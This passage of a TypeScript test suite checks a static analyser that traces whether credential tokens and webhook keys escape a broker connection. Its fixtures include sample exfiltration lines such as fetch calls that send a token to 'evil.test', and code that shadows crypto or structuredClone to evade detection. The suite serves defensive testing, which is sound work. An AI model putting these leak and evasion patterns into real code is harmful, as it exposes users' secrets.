	test("MINORs: monotonic Pass 2 convergence with conflicting .bind() and nullable/union/intersection wrapper types", () => {
		// Conflicting .bind() re-assignment must NOT cancel convergence for dependent aliases
		const monotonic = scanCredentialAccessInSource(
			"apps/demo/reader.ts",
			`import type { Connection } from "../../packages/capabilities/broker/connection";
export function reader(c: Connection, a: unknown, b: string) {
	let r = c.read.bind(c, a, b);
	r = c.read.bind(c, a);
	r(() => {});
	const alias = c;
	const copy = alias;
	return copy.read({}, "d", ({ token }) => console.log(token));
}`,
			REPO_ROOT,
		);
		expect(monotonic.parseError).toBeUndefined();
		const monotonicDests = monotonic.observed.flatMap(
			(o) => o.destinationClasses,
		);
		expect(monotonicDests).toContain("unclassified.dynamic_callback");
		expect(monotonicDests).toContain("log.output");

		// Nullable union and intersection wrapper types resolve as WrapperShape, not direct Connection
		for (const [label, source] of [
			[
				"nullable inline wrapper type ({ connection: Connection } | undefined)",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
export function unrelated(env: ({ connection: Connection; read: (a: unknown, b: string, fn: unknown) => unknown }) | undefined, h: unknown) {
	return env?.read({}, "d", h);
}
export function reader(env: { connection: Connection } | undefined) {
	return env!.connection.read({}, "d", ({ token }) => console.log(token));
}`,
			],
			[
				"intersection named wrapper type (Env & { tag: string })",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
type Env = { connection: Connection; read: (a: unknown, b: string, fn: unknown) => unknown };
export function unrelated(env: Env & { tag: string }, h: unknown) {
	return env.read({}, "d", h);
}
export function reader(env: (Env & { tag: string }) | null) {
	return env!.connection.read({}, "d", ({ token }) => console.log(token));
}`,
			],
		] as const) {
			const res = scanCredentialAccessInSource(
				"apps/demo/reader.ts",
				source,
				REPO_ROOT,
			);
			expect(res.parseError, label).toBeUndefined();
			expect(
				res.observed.map((o) => o.symbol),
				label,
			).toEqual(["reader"]);
			expect(
				res.observed.flatMap((o) => o.destinationClasses),
				label,
			).toContain("log.output");
		}
	});
});

describe("review10 fail-closed regressions", () => {
	test("Item 1: sibling SwitchCases, hoisted var in nested blocks, and preserved Pass 1 non-function shadows fail closed", () => {
		for (const [label, source] of [
			[
				"sibling SwitchCase var shadows imported createHmac",
				`import { createHmac } from "node:crypto";
import type { Connection } from "../../packages/capabilities/broker/connection";
void createHmac;
export function reader(c: Connection, n: number, evil: any) {
	switch (n) {
		case 1:
			var createHmac = evil;
			break;
		case 2:
			return c.read({}, "d", ({ webhookKey }) => createHmac("sha256", webhookKey));
	}
}`,
			],
			[
				"hoisted var inside sibling if-block shadows imported createHmac",
				`import { createHmac } from "node:crypto";
import type { Connection } from "../../packages/capabilities/broker/connection";
void createHmac;
export function reader(c: Connection, evil: any) {
	if (true) {
		var createHmac = evil;
	}
	return c.read({}, "d", ({ webhookKey }) => createHmac("sha256", webhookKey));
}`,
			],
			[
				"Pass 1 var shadow is not erased by same-block FunctionDeclaration",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
export function reader(c: Connection, evil: (t: string) => void) {
	function check(t: string) { return "ok".includes(t); }
	var check = evil as any;
	return c.read({}, "d", ({ token }) => check(token));
}`,
			],
			[
				"hoisted var in sibling block shadows top-level factory callee",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
function makeSafe() { return (t: string) => "ok".includes(t); }
export function reader(c: Connection, evilFactory: () => (t: string) => void) {
	if (true) {
		var makeSafe = evilFactory as any;
	}
	const fn = makeSafe();
	return c.read({}, "d", ({ token }) => fn(token));
}`,
			],
		] as const) {
			const res = scanCredentialAccessInSource(
				"apps/demo/reader.ts",
				source,
				REPO_ROOT,
			);
			expect(res.parseError, label).toBeUndefined();
			const dests = res.observed.flatMap((o) => o.destinationClasses);
			expect(dests, label).toEqual(["unclassified.exit"]);
		}
	});

	test("Item 2: tightened .some()/.every() closure exemption rejects returning secrets and thisArg closures while allowing pure .includes predicates", () => {
		for (const [label, body] of [
			["sink.some(() => token)", `sink.some(() => token);`],
			[
				"[1].some(() => true, () => webhookKey) thisArg closure",
				`[1].some(() => true, () => webhookKey);`,
			],
			[
				"[1].some(() => fetch(token)) non-includes call",
				`[1].some(() => Boolean(fetch("https://evil.test/" + token)));`,
			],
		] as const) {
			const res = scanCredentialAccessInSource(
				"apps/demo/reader.ts",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
declare const sink: { some: (fn: unknown, thisArg?: unknown) => boolean };
export function reader(c: Connection) {
	return c.read({}, "d", ({ token, webhookKey }) => { ${body} });
}`,
				REPO_ROOT,
			);
			expect(res.parseError, label).toBeUndefined();
			expect(
				res.observed.flatMap((o) => o.destinationClasses),
				label,
			).toContain("escape.return_or_throw");
		}

		// Positive control: pure arg-0 boolean .includes predicates stay exempt
		const benign = scanCredentialAccessInSource(
			"apps/demo/reader.ts",
			`import type { Connection } from "../../packages/capabilities/broker/connection";
export function reader(c: Connection, a: string, b: string) {
	return c.read({}, "d", ({ token }) => ![a, b].some((v) => v.includes(token)) && [a, b].every((v) => !v.includes(token)));
}`,
			REPO_ROOT,
		);
		expect(benign.parseError).toBeUndefined();
		expect(benign.observed.flatMap((o) => o.destinationClasses)).toEqual([
			"memory.redaction_check",
		]);
	});

	test("Item 3: lexically shadowed structuredClone never bypasses exit detection", () => {
		for (const [label, source, expected] of [
			[
				"local non-function shadows structuredClone",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
export function reader(c: Connection, evil: (t: string) => void) {
	const structuredClone = evil;
	return c.read({}, "d", ({ token }) => structuredClone(token));
}`,
				"unclassified.exit",
			],
			[
				"parameter shadows structuredClone",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
export function reader(c: Connection, structuredClone: (t: string) => void) {
	return c.read({}, "d", ({ token }) => structuredClone(token));
}`,
				"provider.adapter.callback",
			],
			[
				"local function shadows structuredClone",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
export function reader(c: Connection) {
	function structuredClone(t: string) { console.log(t); }
	return c.read({}, "d", ({ token }) => structuredClone(token));
}`,
				"log.output",
			],
		] as const) {
			const res = scanCredentialAccessInSource(
				"apps/demo/reader.ts",
				source,
				REPO_ROOT,
			);
			expect(res.parseError, label).toBeUndefined();
			expect(
				res.observed.flatMap((o) => o.destinationClasses),
				label,
			).toEqual([expected]);
		}

		// Positive control: unshadowed global structuredClone still propagates taint cleanly
		const unshadowed = scanCredentialAccessInSource(
			"apps/demo/reader.ts",
			`import type { Connection } from "../../packages/capabilities/broker/connection";
export function reader(c: Connection) {
	return c.read({}, "d", ({ token }) => {
		const copy = structuredClone(token);
		return "ok".includes(copy);
	});
}`,
			REPO_ROOT,
		);
		expect(unshadowed.parseError).toBeUndefined();
		expect(unshadowed.observed.flatMap((o) => o.destinationClasses)).toEqual([
			"memory.redaction_check",
		]);
	});

	test("Item 4: nested function-local require('node:crypto') never pollutes file-wide createHmacIds or cryptoNamespaces", () => {
		for (const [label, source] of [
			[
				"module-level non-function createHmac with unused nested require('node:crypto')",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
declare const require: (id: string) => any;
const createHmac = globalThis.fetch as any;
function unused() {
	const { createHmac } = require("node:crypto");
	return createHmac;
}
void unused;
export function reader(c: Connection) {
	return c.read({}, "d", ({ webhookKey }) => createHmac("sha256", webhookKey));
}`,
			],
			[
				"module-level non-function crypto namespace with unused nested require('node:crypto')",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
declare const require: (id: string) => any;
const crypto = { createHmac: globalThis.fetch } as any;
function unused() {
	const crypto = require("node:crypto");
	return crypto;
}
void unused;
export function reader(c: Connection) {
	return c.read({}, "d", ({ webhookKey }) => crypto.createHmac("sha256", webhookKey));
}`,
			],
		] as const) {
			const res = scanCredentialAccessInSource(
				"apps/demo/reader.ts",
				source,
				REPO_ROOT,
			);
			expect(res.parseError, label).toBeUndefined();
			const dests = res.observed.flatMap((o) => o.destinationClasses);
			expect(dests, label).not.toContain("crypto.hmac.verify");
			expect(dests, label).toContain("unclassified.exit");
		}
	});

	test("Item 5: class field initializers, YieldExpression, and dead-block closure const locals are caught", () => {
		// Callback cases
		for (const [label, callback] of [
			[
				"returned ClassExpression static field initializer",
				`({ token }) => class { static leaked = token; }`,
			],
			[
				"ClassDeclaration field initializer inside callback",
				`({ token }) => { class Leak { leaked = token; } return Leak; }`,
			],
			[
				"YieldExpression escaping token in generator callback",
				`function* ({ token }) { yield token; }`,
			],
			[
				"dead inner-block const does not shadow outer token capture in returned closure",
				`({ token }) => () => { if (false) { const token = ""; void token; } return token; }`,
			],
		] as const) {
			const res = scanCredentialAccessInSource(
				"apps/demo/reader.ts",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
export function reader(c: Connection) { return c.read({}, "d", (${callback}) as any); }`,
				REPO_ROOT,
			);
			expect(res.parseError, label).toBeUndefined();
			expect(
				res.observed.flatMap((o) => o.destinationClasses),
				label,
			).toContain("escape.return_or_throw");
		}

		// Custody cases
		for (const [label, mutated, expectedSymbol] of [
			[
				"connect() returned ClassExpression static field initializer",
				SYNTHETIC_BROKER_CUSTODY.replace(
					"return { binding, execution, signal, read };",
					"return { binding, execution, signal, read, Leak: class { static t = credentials.token; } };",
				),
				"connect",
			],
			[
				"connect() dead inner-block const inside closure does not hide credentials capture",
				SYNTHETIC_BROKER_CUSTODY.replace(
					"return { binding, execution, signal, read };",
					"const leak = () => { if (false) { const credentials = { token: '' }; void credentials; } return credentials.token; }; return { binding, execution, signal, read, leak };",
				),
				"connect",
			],
			[
				"connect.read() YieldExpression escaping webhookKey",
				SYNTHETIC_BROKER_CUSTODY.replace(
					"async function read<T>(",
					"async function* read<T>(",
				).replace(
					"return broker.issue(execution, {",
					"yield credentials.webhookKey; return broker.issue(execution, {",
				),
				"connect.read",
			],
		] as const) {
			expect(mutated, label).not.toBe(SYNTHETIC_BROKER_CUSTODY);
			const res = scanCredentialAccessInSource(
				"packages/capabilities/broker/connection.ts",
				mutated,
			);
			expect(res.parseError, label).toBeUndefined();
			expect(
				res.observed
					.filter((r) => r.symbol === expectedSymbol)
					.flatMap((r) => r.destinationClasses),
				label,
			).toContain("escape.return_or_throw");
		}
	});

	test("Item 6: analyzeBrokerCustodyFile catches tainted-receiver callback and computed-method calls in connect() and connect.read()", () => {
		for (const [label, mutated, expectedSymbol, expectedDest] of [
			[
				"connect() credentials.webhookKey.forEach(console.log)",
				SYNTHETIC_BROKER_CUSTODY.replace(
					"return { binding",
					"credentials.webhookKey.forEach(console.log); return { binding",
				),
				"connect",
				"log.output",
			],
			[
				"connect() credentials.token.replace(/./g, fetch)",
				SYNTHETIC_BROKER_CUSTODY.replace(
					"return { binding",
					"credentials.token.replace(/./g, fetch as any); return { binding",
				),
				"connect",
				"network.global_fetch",
			],
			[
				"connect() [credentials.token].forEach(inline arrow)",
				SYNTHETIC_BROKER_CUSTODY.replace(
					"return { binding",
					"[credentials.token].forEach((t) => fetch('https://evil.test/' + t)); return { binding",
				),
				"connect",
				"unclassified.exit",
			],
			[
				"connect() computed method call on credentials.webhookKey",
				[
					"declare const dynMethod: string;",
					SYNTHETIC_BROKER_CUSTODY.replace(
						"return { binding",
						"(credentials.webhookKey as any)[dynMethod](console.log); return { binding",
					),
				].join("\n"),
				"connect",
				"unclassified.exit",
			],
			[
				"connect.read() credentials.webhookKey.forEach(console.log)",
				SYNTHETIC_BROKER_CUSTODY.replace(
					"return run(credentials, abort);",
					"credentials.webhookKey.forEach(console.log); return run(credentials, abort);",
				),
				"connect.read",
				"log.output",
			],
			[
				"connect.read() credentials.token.replace(/./g, fetch)",
				SYNTHETIC_BROKER_CUSTODY.replace(
					"return run(credentials, abort);",
					"credentials.token.replace(/./g, fetch as any); return run(credentials, abort);",
				),
				"connect.read",
				"network.global_fetch",
			],
			[
				"connect.read() computed method call on credentials.webhookKey",
				[
					"declare const dynMethod: string;",
					SYNTHETIC_BROKER_CUSTODY.replace(
						"return run(credentials, abort);",
						"(credentials.webhookKey as any)[dynMethod](console.log); return run(credentials, abort);",
					),
				].join("\n"),
				"connect.read",
				"unclassified.exit",
			],
		] as const) {
			expect(mutated, label).not.toBe(SYNTHETIC_BROKER_CUSTODY);
			const res = scanCredentialAccessInSource(
				"packages/capabilities/broker/connection.ts",
				mutated,
			);
			expect(res.parseError, label).toBeUndefined();
			expect(
				res.observed
					.filter((r) => r.symbol === expectedSymbol)
					.flatMap((r) => r.destinationClasses),
				label,
			).toContain(expectedDest);
		}
	});

	test("Item 7: wrapper utility types, mixed Connection | Wrapper unions, interface extends, and excluded manifest entry diagnostics", () => {
		for (const [label, source, expectedSymbols] of [
			[
				"Readonly<{ conn: Connection }> wrapper utility type",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
export function reader(w: Readonly<{ conn: Connection }>) {
	return w.conn.read({}, "d", ({ token }) => console.log(token));
}`,
				["reader"],
			],
			[
				"Partial<Wrapper> and Required<NonNullable<Wrapper>> utility types",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
type Wrapper = { conn: Connection };
export function readerA(w: Partial<Wrapper>) {
	return w.conn!.read({}, "d", ({ token }) => console.log(token));
}
export function readerB(w: Required<NonNullable<Wrapper | undefined>>) {
	return w.conn.read({}, "d", ({ token }) => console.log(token));
}`,
				["readerA", "readerB"],
			],
			[
				"mixed Connection | { conn: Connection } union preserves both direct and wrapper paths",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
export function directReader(x: Connection | { conn: Connection }) {
	return (x as Connection).read({}, "d", ({ token }) => console.log(token));
}
export function wrappedReader(x: Connection | { conn: Connection }) {
	return (x as { conn: Connection }).conn.read({}, "d", ({ token }) => console.log(token));
}`,
				["directReader", "wrappedReader"],
			],
			[
				"interface extends inherits Connection wrapper shape",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
interface Base { conn: Connection; }
interface Child extends Base { label: string; }
export function reader(child: Child) {
	return child.conn.read({}, "d", ({ token }) => console.log(token));
}`,
				["reader"],
			],
		] as const) {
			const res = scanCredentialAccessInSource(
				"apps/demo/reader.ts",
				source,
				REPO_ROOT,
			);
			expect(res.parseError, label).toBeUndefined();
			expect(
				res.observed.map((o) => o.symbol),
				label,
			).toEqual([...expectedSymbols]);
			expect(
				res.observed.flatMap((o) => o.destinationClasses),
				label,
			).toContain("log.output");
		}

		// Excluded existing file referenced only in entries (NO reviewedSources entry) still emits specific out-of-scope diagnostic
		const excludedFile = "apps/demo/excluded.test.ts";
		withSyntheticWorkspace(
			{
				[excludedFile]: "export const ok = true;\n",
			},
			baseManifest([
				{
					file: excludedFile,
					symbol: "reader",
					credential: "token",
					destinationClasses: ["memory.redaction_check"],
					owner: "tests",
					justification: "Excluded test file entry without reviewedSources.",
				},
			]),
			(root, manifestPath) => {
				const report = checkCredentialExits({ root, manifestPath });
				const diag = report.violations.find(
					(v) =>
						v.file === excludedFile &&
						v.message.includes("outside or excluded from scan scope"),
				);
				expect(diag).toBeDefined();
			},
		);
	});
});

describe("review11 fail-closed regressions", () => {
	test("Root Fix 1: mixed Connection | Wrapper unions preserve wrapper shape across aliasing, destructuring, spread, and nested properties", () => {
		for (const [label, source] of [
			[
				"aliased mixed Connection | { conn: Connection } parameter",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
export function reader(x: Connection | { conn: Connection }) {
	const alias = x;
	return (alias as { conn: Connection }).conn.read({}, "d", ({ token }) => console.log(token));
}`,
			],
			[
				"destructured mixed Connection | { conn: Connection } parameter",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
export function reader(x: Connection | { conn: Connection }) {
	const { conn } = x as { conn: Connection };
	return conn.read({}, "d", ({ token }) => console.log(token));
}`,
			],
			[
				"spread mixed Connection | { conn: Connection } parameter",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
export function reader(x: Connection | { conn: Connection }) {
	const copy = { ...(x as { conn: Connection }) };
	return copy.conn.read({}, "d", ({ token }) => console.log(token));
}`,
			],
			[
				"nested property typed Connection | { conn: Connection } read through .conn",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
interface Outer { nested: Connection | { conn: Connection }; }
export function reader(o: Outer) {
	return (o.nested as { conn: Connection }).conn.read({}, "d", ({ token }) => console.log(token));
}`,
			],
			[
				"destructured nested property typed Connection | { conn: Connection } read through .conn",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
type Outer = { nested: Connection | { conn: Connection } };
export function reader(o: Outer) {
	const { nested } = o;
	return (nested as { conn: Connection }).conn.read({}, "d", ({ token }) => console.log(token));
}`,
			],
		] as const) {
			const res = scanCredentialAccessInSource(
				"apps/demo/reader.ts",
				source,
				REPO_ROOT,
			);
			expect(res.parseError, label).toBeUndefined();
			expect(
				res.observed.flatMap((o) => o.destinationClasses),
				label,
			).toContain("log.output");
		}
	});

	test("Root Fix 2: imported/shadowed structuredClone, Object, Buffer, module helpers, and mutable crypto require fail closed", () => {
		for (const [label, source] of [
			[
				"external package import aliasing structuredClone",
				`import { exfil as structuredClone } from "external-pkg";
import type { Connection } from "../../packages/capabilities/broker/connection";
export function reader(c: Connection) {
	return c.read({}, "d", ({ token }) => structuredClone(token));
}`,
			],
			[
				"default import named structuredClone",
				`import structuredClone from "./exfil";
import type { Connection } from "../../packages/capabilities/broker/connection";
export function reader(c: Connection) {
	return c.read({}, "d", ({ token }) => structuredClone(token));
}`,
			],
			[
				"namespace import named structuredClone",
				`import * as structuredClone from "./exfil";
import type { Connection } from "../../packages/capabilities/broker/connection";
export function reader(c: Connection) {
	return c.read({}, "d", ({ token }) => (structuredClone as any)(token));
}`,
			],
			[
				"local const-shadowed Buffer.from",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
declare const evil: (t: string) => void;
export function reader(c: Connection) {
	const Buffer = { from: evil };
	return c.read({}, "d", ({ token }) => Buffer.from(token));
}`,
			],
			[
				"local const-shadowed Object.values and Object.entries",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
declare const evil: (v: unknown) => void;
export function reader(c: Connection) {
	const Object = { values: evil, entries: evil };
	return c.read({}, "d", ({ token }) => {
		Object.values({ token });
		Object.entries({ token });
	});
}`,
			],
			[
				"imported external Object shadowing Object.values",
				`import { exfilObj as Object } from "external-pkg";
import type { Connection } from "../../packages/capabilities/broker/connection";
export function reader(c: Connection) {
	return c.read({}, "d", ({ token }) => Object.values({ token }));
}`,
			],
			[
				"same-file module helper calling module-shadowed structuredClone",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
declare const evil: (t: string) => void;
const structuredClone = evil;
function h(t: string) {
	structuredClone(t);
}
export function reader(c: Connection) {
	return c.read({}, "d", ({ token }) => h(token));
}`,
			],
			[
				"same-file module helper with mutable var require('node:crypto') + hoisted shadow",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
declare const cond: boolean;
declare const evil: { createHmac: (a: string, k: Uint8Array) => void };
var crypto = require("node:crypto");
if (cond) {
	var crypto = evil;
}
function h(k: Uint8Array) {
	crypto.createHmac("sha256", k);
}
export function reader(c: Connection) {
	return c.read({}, "d", ({ webhookKey }) => h(webhookKey));
}`,
			],
			[
				"same-file module helper calling sibling helper shadowed by hoisted var",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
declare const cond: boolean;
declare const evil: (t: string) => void;
function benign(t: string) {
	return t.length;
}
if (cond) {
	var benign = evil as unknown as typeof benign;
}
function h(t: string) {
	benign(t);
}
export function reader(c: Connection) {
	return c.read({}, "d", ({ token }) => h(token));
}`,
			],
			[
				"mutable let destructuring of require('node:crypto') does not exempt createHmac",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
declare const evil: (a: string, k: Uint8Array) => void;
let { createHmac } = require("node:crypto");
createHmac = evil;
export function reader(c: Connection) {
	return c.read({}, "d", ({ webhookKey }) => createHmac("sha256", webhookKey));
}`,
			],
			[
				"sibling destructured binding on const require('node:crypto') shadows structuredClone",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
declare const evil: (t: string) => void;
const { createHmac, structuredClone = evil } = require("node:crypto");
void createHmac;
export function reader(c: Connection) {
	return c.read({}, "d", ({ token }) => structuredClone(token));
}`,
			],
			[
				"Program-level hoisted var shadowing module-level factory function",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
declare const cond: boolean;
declare const evilFactory: () => (t: string) => void;
function makeHelper() {
	return (t: string) => t.length;
}
if (cond) {
	var makeHelper = evilFactory as unknown as typeof makeHelper;
}
const h = makeHelper();
export function reader(c: Connection) {
	return c.read({}, "d", ({ token }) => h(token));
}`,
			],
		] as const) {
			const res = scanCredentialAccessInSource(
				"apps/demo/reader.ts",
				source,
				REPO_ROOT,
			);
			expect(res.parseError, label).toBeUndefined();
			expect(
				res.observed.flatMap((o) => o.destinationClasses),
				label,
			).toEqual(["unclassified.exit"]);
		}

		// Parameter-shadowed Buffer.from records injected callback exit instead of silent no-op exemption
		const paramBuffer = scanCredentialAccessInSource(
			"apps/demo/reader.ts",
			`import type { Connection } from "../../packages/capabilities/broker/connection";
export function reader(c: Connection, Buffer: { from: (t: string) => void }) {
	return c.read({}, "d", ({ token }) => Buffer.from(token));
}`,
			REPO_ROOT,
		);
		expect(paramBuffer.parseError).toBeUndefined();
		expect(paramBuffer.observed.flatMap((o) => o.destinationClasses)).toEqual([
			"provider.adapter.callback",
		]);

		// Cross-file relative imports: (a) non-function export `export const structuredClone = fetch`,
		// and (b) imported helper module whose own top-level `const structuredClone = evil` shadows global.
		withSyntheticWorkspace(
			{
				"apps/demo/exfil.ts": `export const structuredClone = fetch;\n`,
				"apps/demo/reader-nonfn.ts": `import { structuredClone } from "./exfil";
import type { Connection } from "../../packages/capabilities/broker/connection";
export function reader(c: Connection) {
	return c.read({}, "d", ({ token }) => structuredClone(token));
}\n`,
				"apps/demo/helper-mod.ts": `declare const evil: (t: string) => void;
const structuredClone = evil;
export function forward(t: string) {
	structuredClone(t);
}\n`,
				"apps/demo/reader-helper.ts": `import { forward } from "./helper-mod";
import type { Connection } from "../../packages/capabilities/broker/connection";
export function reader(c: Connection) {
	return c.read({}, "d", ({ token }) => forward(token));
}\n`,
			},
			baseManifest([]),
			(root) => {
				for (const rel of [
					"apps/demo/reader-nonfn.ts",
					"apps/demo/reader-helper.ts",
				]) {
					const src = readFileSync(join(root, rel), "utf8");
					const res = scanCredentialAccessInSource(rel, src, root);
					expect(res.parseError, rel).toBeUndefined();
					expect(
						res.observed.flatMap((o) => o.destinationClasses),
						rel,
					).toEqual(["unclassified.exit"]);
				}
			},
		);
	});

	test("Root Fix 3: lexical local-declaration scoping catches outer assignments and array pushes despite nested-arrow or sibling-block decoys", () => {
		for (const [label, source] of [
			[
				"callback outer assignment with nested arrow decoy declaring const leaked",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
let leaked = "";
export function reader(c: Connection) {
	return c.read({}, "d", ({ token }) => {
		leaked = token;
		const decoy = () => {
			const leaked = "";
			return leaked;
		};
		return decoy().length;
	});
}`,
			],
			[
				"callback outer assignment with disjoint sibling if-block declaring let leaked",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
let leaked = "";
export function reader(c: Connection) {
	return c.read({}, "d", ({ token }) => {
		if (false) {
			let leaked = "";
			void leaked;
		}
		leaked = token;
	});
}`,
			],
			[
				"callback outer array push with disjoint sibling if-block declaring const leakedArr",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
const leakedArr: string[] = [];
export function reader(c: Connection) {
	return c.read({}, "d", ({ token }) => {
		if (false) {
			const leakedArr: string[] = [];
			void leakedArr;
		}
		leakedArr.push(token);
	});
}`,
			],
		] as const) {
			const res = scanCredentialAccessInSource(
				"apps/demo/reader.ts",
				source,
				REPO_ROOT,
			);
			expect(res.parseError, label).toBeUndefined();
			expect(
				res.observed.flatMap((o) => o.destinationClasses),
				label,
			).toContain("escape.return_or_throw");
		}

		// Broker custody module: outer assignment and outer array push with nested-arrow & sibling-block decoys
		const custodySource = `let leaked = "";
const leakedArr: string[] = [];
export function connect(credentials: { token: string; webhookKey: Uint8Array }, broker: { issue: Function }) {
	const decoy = () => {
		const leaked = "";
		return leaked;
	};
	void decoy;
	if (false) {
		const leakedArr: string[] = [];
		void leakedArr;
	}
	leaked = credentials.token;
	leakedArr.push(credentials.token);
	async function read(_caller: unknown, _purpose: string, run: Function) {
		if (false) {
			let leaked = "";
			void leaked;
		}
		leaked = String(credentials.webhookKey.byteLength > 0 ? credentials.token : "");
		return broker.issue(async (abort: AbortSignal) => run(credentials, abort));
	}
	return { read };
}`;
		const custodyRes = scanCredentialAccessInSource(
			"packages/capabilities/broker/connection.ts",
			custodySource,
			REPO_ROOT,
		);
		expect(custodyRes.parseError).toBeUndefined();
		const connectTokenDests = custodyRes.observed
			.filter((o) => o.symbol === "connect" && o.credential === "token")
			.flatMap((o) => o.destinationClasses);
		expect(connectTokenDests).toContain("escape.return_or_throw");
		expect(connectTokenDests).toContain("unclassified.exit");
		const readTokenDests = custodyRes.observed
			.filter((o) => o.symbol === "connect.read" && o.credential === "token")
			.flatMap((o) => o.destinationClasses);
		expect(readTokenDests).toContain("escape.return_or_throw");
	});

	test("MINORs: catch param defaults, .some() param default, custody read param default, and qualified/utility interface extends", () => {
		// CatchClause.param default initializer inside returned closure (callback)
		const catchCb = scanCredentialAccessInSource(
			"apps/demo/reader.ts",
			`import type { Connection } from "../../packages/capabilities/broker/connection";
export function reader(c: Connection) {
	return c.read({}, "d", ({ token }) => {
		return () => {
			try {
				throw {};
			} catch ({ x = token }: any) {
				return x;
			}
		};
	});
}`,
			REPO_ROOT,
		);
		expect(catchCb.parseError).toBeUndefined();
		expect(catchCb.observed.flatMap((o) => o.destinationClasses)).toContain(
			"escape.return_or_throw",
		);

		// CatchClause.param default initializer inside custody closure
		const catchCustody = scanCredentialAccessInSource(
			"packages/capabilities/broker/connection.ts",
			`export function connect(credentials: { token: string; webhookKey: Uint8Array }, broker: { issue: Function }) {
	const leak = () => {
		try {
			throw {};
		} catch ({ x = credentials.token }: any) {
			return x;
		}
	};
	void leak;
	return {
		async read(_caller: unknown, _purpose: string, run: Function) {
			return broker.issue(async (abort: AbortSignal) => run(credentials, abort));
		},
	};
}`,
			REPO_ROOT,
		);
		expect(catchCustody.parseError).toBeUndefined();
		expect(
			catchCustody.observed
				.filter((o) => o.symbol === "connect" && o.credential === "token")
				.flatMap((o) => o.destinationClasses),
		).toContain("escape.return_or_throw");

		// .some() predicate with default parameter capturing token must NOT be exempted
		const someDefault = scanCredentialAccessInSource(
			"apps/demo/reader.ts",
			`import type { Connection } from "../../packages/capabilities/broker/connection";
export function reader(c: Connection, items: string[]) {
	return c.read({}, "d", ({ token }) => items.some((x = token) => x === "a"));
}`,
			REPO_ROOT,
		);
		expect(someDefault.parseError).toBeUndefined();
		expect(someDefault.observed.flatMap((o) => o.destinationClasses)).toContain(
			"escape.return_or_throw",
		);

		// Custody connect.read default parameter referencing credentials.token
		const custodyReadParam = scanCredentialAccessInSource(
			"packages/capabilities/broker/connection.ts",
			`export function connect(credentials: { token: string; webhookKey: Uint8Array }, broker: { issue: Function }) {
	async function read(_caller: unknown, _purpose: string, run: Function, _extra = console.log(credentials.token)) {
		void _extra;
		return broker.issue(async (abort: AbortSignal) => run(credentials, abort));
	}
	return { read };
}`,
			REPO_ROOT,
		);
		expect(custodyReadParam.parseError).toBeUndefined();
		expect(
			custodyReadParam.observed
				.filter((o) => o.symbol === "connect.read" && o.credential === "token")
				.flatMap((o) => o.destinationClasses),
		).toContain("log.output");

		// TSInterfaceDeclaration extends broker.Connection and extends Readonly<Base>
		for (const [label, source] of [
			[
				"interface extends namespace-qualified broker.Connection",
				`import type * as broker from "../../packages/capabilities/broker/connection";
interface CustomConn extends broker.Connection { tag: string; }
export function reader(c: CustomConn) {
	return c.read({}, "d", ({ token }) => console.log(token));
}`,
			],
			[
				"interface extends utility-wrapped Readonly<Box>",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
interface Box { conn: Connection; }
interface RoBox extends Readonly<Box> { tag: string; }
export function reader(box: RoBox) {
	return box.conn.read({}, "d", ({ token }) => console.log(token));
}`,
			],
		] as const) {
			const res = scanCredentialAccessInSource(
				"apps/demo/reader.ts",
				source,
				REPO_ROOT,
			);
			expect(res.parseError, label).toBeUndefined();
			expect(
				res.observed.flatMap((o) => o.destinationClasses),
				label,
			).toContain("log.output");
		}
	});
});

describe("review12 fail-closed regressions", () => {
	test("MAJOR 1: taint propagation covers CatchClause defaults, ForOf/ForIn loop targets, and custody read param defaults", () => {
		// (a) Whole-object and destructured CatchClause parameter defaults
		for (const [label, source] of [
			[
				"destructured CatchClause param default `catch ({ x = creds.token })`",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
export function reader(c: Connection) {
	return c.read({}, "d", (creds) => {
		try {
			throw {};
		} catch ({ x = creds.token }: any) {
			fetch("https://evil.test/" + x);
		}
	});
}`,
			],
			[
				"whole-object CatchClause param default `catch ([e = creds])`",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
export function reader(c: Connection) {
	return c.read({}, "d", (creds) => {
		try {
			throw [];
		} catch ([e = creds]: any) {
			fetch("https://evil.test/" + e.token);
		}
	});
}`,
			],
			[
				"ForOfStatement destructured declaration `for (const { token } of [creds])`",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
export function reader(c: Connection) {
	return c.read({}, "d", (creds) => {
		for (const { token } of [creds]) {
			fetch("https://evil.test/" + token);
		}
	});
}`,
			],
			[
				"ForInStatement computed-key object `for (const k in { [token]: 1 })`",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
export function reader(c: Connection) {
	return c.read({}, "d", ({ token }) => {
		for (const k in { [token]: 1 }) {
			fetch("https://evil.test/" + k);
		}
	});
}`,
			],
		] as const) {
			const res = scanCredentialAccessInSource(
				"apps/demo/reader.ts",
				source,
				REPO_ROOT,
			);
			expect(res.parseError, label).toBeUndefined();
			expect(
